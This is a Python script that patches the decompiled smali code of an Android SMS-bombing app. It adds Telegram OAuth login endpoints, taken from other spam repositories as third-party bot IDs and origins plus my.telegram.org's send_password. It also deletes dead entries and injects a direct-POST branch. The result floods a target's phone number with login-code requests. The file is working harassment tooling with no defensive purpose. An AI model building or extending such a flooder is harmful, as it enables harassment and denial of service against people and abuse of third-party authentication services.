# -*- coding: utf-8 -*-
"""Add Telegram OAuth endpoints to the OpenSMSBomber Telegram provider.

Mechanics discovered from the decompiled app (see docs/ANALYSIS.md, docs/TG_ENDPOINTS.md):
  * `o72` case 0x16 builds the telegram sender list as `x63(url, bot_id)` entries
    and `qt1.l` adds it as `c4(23)` when the `telegram_auth` toggle is on.
  * `y63` case 0 turns every entry into
        POST https://oauth.telegram.org/auth/request?bot_id=<bot_id>&origin=<url>&return_to=<url>
        body: phone=<number>   (Content-Type: application/x-www-form-urlencoded)
  * `x63.b` == Telegram bot_id.  `x63.b == 0` means "post directly to x63.a".

This script appends the endpoints collected from
  yesbabta/fragmentspam, antisuck/SpamCodeTelegram,
  Samsushkacvc/Grobovsheke-SmsBomber
to both mirrored source trees (repo/ and work_dex/).
Run: python patch_telegram_endpoints.py   (idempotent: re-runs only rewrite the block,
     работая из корня репозитория; из рабочей папки проекта правит repo/ и work_dex/ одновременно)
"""
import os

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

ENDPOINTS = [
    # verified with GET https://oauth.telegram.org/auth/request -> "POST required"
    ("https://mipped.com", 466141824),
    ("https://testwidgetbot.herokuapp.com", 535136360),
    ("https://console.bot4shop.com", 883734075),
    # direct POST {phone:...} endpoints (x63.b == 0 -> url is used as is)
    ("https://my.telegram.org/auth/send_password", 0),
]

MARKER = "    # Telegram endpoints appended by tools/patch_telegram_endpoints.py"
BLOCK_END_PREFIX = "    move-object v0, v"

# Индексы в исходном списке o72 (23 записи), которые проба признала мёртвыми.
# Удаляем по убыванию, чтобы не сдвигать оставшиеся индексы.
#   0  tbiz.pro              -> Bot domain invalid
#   1  bot-t.com             -> deprecated
#   8  combot.org            -> deprecated
#  13  dedvpn.com            -> Bot domain invalid
#  14  wizardvpn.app         -> deprecated
#  15  botconsole.net        -> deprecated
#  19  www.gate.io           -> Bot domain invalid
REMOVE_INDICES = [19, 15, 14, 13, 8, 1, 0]

O72_ANCHOR = """    invoke-static {v0}, Ltx;->u([Ljava/lang/Object;)Ljava/util/List;

    .line 525
    .line 526
    .line 527
    move-result-object v0
"""

Y63_HEAD = """    :pswitch_0
    check-cast p1, Lym2;
"""

Y63_F_TAIL = "    invoke-static {p1, v0, v2}, Let3;->F(Lym2;Ljava/lang/String;Lwx0;)V\n"


def build_block():
    """Registers stay below v16 on purpose: plain invoke-* cannot encode higher."""
    out = [
        MARKER,
        "    new-instance v2, Ljava/util/ArrayList;",
        "    invoke-direct {v2}, Ljava/util/ArrayList;-><init>()V",
        "    invoke-virtual {v2, v0}, Ljava/util/ArrayList;->addAll(Ljava/util/Collection;)Z",
    ]
    for idx in REMOVE_INDICES:
        out += [
            "    const/16 v7, 0x%x" % idx,
            "    invoke-virtual {v2, v7}, Ljava/util/ArrayList;->remove(I)Ljava/lang/Object;",
        ]
    for url, bot in ENDPOINTS:
        out += [
            '    const-string v3, "%s"' % url,
            "    const-wide v4, 0x%xL" % bot,
            "    new-instance v6, Lx63;",
            "    invoke-direct {v6, v3, v4, v5}, Lx63;-><init>(Ljava/lang/String;J)V",
            "    invoke-virtual {v2, v6}, Ljava/util/ArrayList;->add(Ljava/lang/Object;)Z",
        ]
    out.append("    move-object v0, v2")
    return out


def patch_o72(path):
    lines = open(path, encoding="utf-8").read().splitlines()
    block = build_block()
    if any(l.startswith(MARKER) for l in lines):
        start = next(i for i, l in enumerate(lines) if l.startswith(MARKER))
        end = next(i for i in range(start, len(lines)) if lines[i].startswith(BLOCK_END_PREFIX))
        lines[start:end + 1] = block
        action = "rewritten"
    else:
        anchor = O72_ANCHOR.splitlines()
        idx = [
            i
            for i in range(len(lines) - len(anchor) + 1)
            if lines[i : i + len(anchor)] == anchor
        ]
        if len(idx) != 1:
            raise SystemExit("o72 anchor not found exactly once in %s" % path)
        at = idx[0] + len(anchor)
        lines[at:at] = [""] + block
        action = "patched"
    open(path, "w", encoding="utf-8", newline="\n").write("\n".join(lines) + "\n")
    return action


def patch_y63(path):
    src = open(path, encoding="utf-8").read()
    if "cond_tg_direct" in src:
        fixed = src.replace("if-nez v6, :cond_tg_direct", "if-eqz v6, :cond_tg_direct")
        if fixed != src:
            open(path, "w", encoding="utf-8", newline="\n").write(fixed)
            return "fixed branch"
        return "already patched"
    if src.count(Y63_HEAD) != 1 or src.count(Y63_F_TAIL) != 1:
        raise SystemExit("y63 anchors not found exactly once in %s" % path)
    head_guard = (
        "    iget-wide v2, p0, Lx63;->b:J\n"
        "    const-wide v4, 0x0L\n"
        "    cmp-long v6, v2, v4\n"
        "    if-nez v6, :cond_tg_direct\n"
    )
    direct = (
        "    goto :cond_tg_continue\n"
        "    :cond_tg_direct\n"
        '    const-string v0, "POST"\n'
        "    invoke-virtual {p1, v0}, Lym2;->d(Ljava/lang/String;)V\n"
        "    iget-object v0, p0, Lx63;->a:Ljava/lang/String;\n"
        "    iput-object v0, p1, Lym2;->f:Ljava/lang/String;\n"
        "    :cond_tg_continue\n"
    )
    src = src.replace(Y63_HEAD, Y63_HEAD + head_guard, 1)
    src = src.replace(Y63_F_TAIL, Y63_F_TAIL + direct, 1)
    open(path, "w", encoding="utf-8", newline="\n").write(src)
    return "patched"


def main():
    trees = [t for t in ("repo", "work_dex") if os.path.isdir(os.path.join(ROOT, t))]
    if not trees and os.path.isdir(os.path.join(ROOT, "apktool_out")):
        trees = [""]  # запуск из самого дерева (repo/tools/)
    if not trees:
        raise SystemExit("no apktool_out tree found near %s" % ROOT)
    for tree in trees:
        for cls, fn in (("o72", patch_o72), ("y63", patch_y63)):
            path = os.path.join(ROOT, tree, "apktool_out", "smali", cls + ".smali")
            print(path, "->", fn(path))


if __name__ == "__main__":
    main()
